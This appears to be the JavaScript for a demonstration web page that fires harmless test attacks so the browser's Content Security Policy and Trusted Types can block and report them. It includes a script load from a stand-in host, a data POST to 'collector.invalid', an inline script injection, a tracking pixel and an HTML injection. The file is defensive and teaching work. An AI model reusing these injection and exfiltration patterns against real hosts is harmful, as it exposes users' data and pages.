// Real, harmless attempts to break the rules in _headers. The browser blocks them and reports back.
// The .invalid addresses can never belong to a real server.
// Browsers may keep static assets for a day (see _headers). After changing a script, style or image,
// raise ?v= everywhere it appears (or rename the image) so nobody mixes old and new files.
import { launch } from './scene.js?v=4';

const EVIL_SRC = 'https://stranger.invalid/evil.js';
const INLINE_CODE = 'window.escaped = true';

// Strict Trusted Types policy: permits only the two harmless test strings above so those two buttons
// still reach and demonstrate CSP script-src, while every other DOM sink on the page stays locked shut.
const demo = window.trustedTypes?.createPolicy('attack-demo', {
  createScriptURL(url) {
    if (url !== EVIL_SRC) throw new TypeError('Blocked by attack-demo policy');
    return url;
  },
  createScript(code) {
    if (code !== INLINE_CODE) throw new TypeError('Blocked by attack-demo policy');
    return code;
  },
});

const attacks = {
  stranger: {
    name: "Load a stranger's script",
    why: 'Scripts may only come from sources I approved.',
    throwIt: () => launch('crate'),
    attempt() {
      const script = document.createElement('script');
      script.src = demo ? demo.createScriptURL(EVIL_SRC) : EVIL_SRC;
      document.head.append(script);
      script.remove();
    },
  },
  send: {
    name: 'Send data to a stranger',
    why: 'The page may not talk to servers I did not approve.',
    throwIt: () => launch('bottle'),
    attempt() {
      fetch('https://collector.invalid/', { method: 'POST', body: 'hello' }).catch(() => {});
    },
  },
  inject: {
    name: 'Inject some code',
    why: 'Code written straight into the page never runs.',
    throwIt: () => launch('coconut'),
    attempt() {
      const script = document.createElement('script');
      script.textContent = demo ? demo.createScript(INLINE_CODE) : INLINE_CODE;
      document.head.append(script);
      script.remove();
    },
  },
  pixel: {
    name: 'Plant a spy pixel',
    why: 'Images may only come from this site.',
    throwIt: () => launch('gull'),
    attempt() {
      new Image().src = 'https://spy.invalid/pixel.gif';
    },
  },
  domxss: {
    name: 'Inject raw HTML',
    why: 'Untrusted strings cannot write to DOM HTML sinks.',
    throwIt: () => launch('anchor'),
    attempt() {
      if (!window.trustedTypes) {
        clearTimeout(waiting.get('domxss'));
        waiting.delete('domxss');
        report('domxss', 'Trusted Types not enforced in this browser');
        return;
      }
      const scratch = document.createElement('div');
      try { scratch.innerHTML = '<b>injected</b>'; } catch {}
    },
  },
};

const log = document.getElementById('log');
const waiting = new Map();

function report(id, result) {
  document.getElementById('empty')?.remove();
  const row = document.createElement('li');
  for (const [tag, text] of [['b', attacks[id].name], ['span', attacks[id].why], ['code', result]]) {
    const part = document.createElement(tag);
    part.textContent = text;
    row.append(part);
  }
  log.prepend(row);
  while (log.children.length > 6) log.lastElementChild.remove();
  // Show the newest entry, even if someone has scrolled down.
  log.scrollTo({ top: 0, behavior: matchMedia('(prefers-reduced-motion: reduce)').matches ? 'auto' : 'smooth' });
}

function attackBehind({ effectiveDirective, blockedURI }) {
  if (effectiveDirective === 'connect-src') return 'send';
  if (effectiveDirective === 'img-src') return 'pixel';
  if (effectiveDirective === 'require-trusted-types-for') return 'domxss';
  if (effectiveDirective.startsWith('script-src')) return blockedURI === 'inline' ? 'inject' : 'stranger';
}

document.addEventListener('securitypolicyviolation', event => {
  const id = attackBehind(event);
  if (!waiting.has(id)) return;
  clearTimeout(waiting.get(id));
  waiting.delete(id);
  report(id, `Blocked by ${event.effectiveDirective}: ${event.blockedURI}`);
});

for (const [id, attack] of Object.entries(attacks)) {
  document.getElementById(id).addEventListener('click', () => {
    if (waiting.has(id)) return;
    attack.throwIt();
    waiting.set(id, setTimeout(() => {
      waiting.delete(id);
      report(id, id === 'inject' && window.escaped ? 'It got through!' : 'The browser reported no block');
    }, 1500));
    attack.attempt();
  });
}
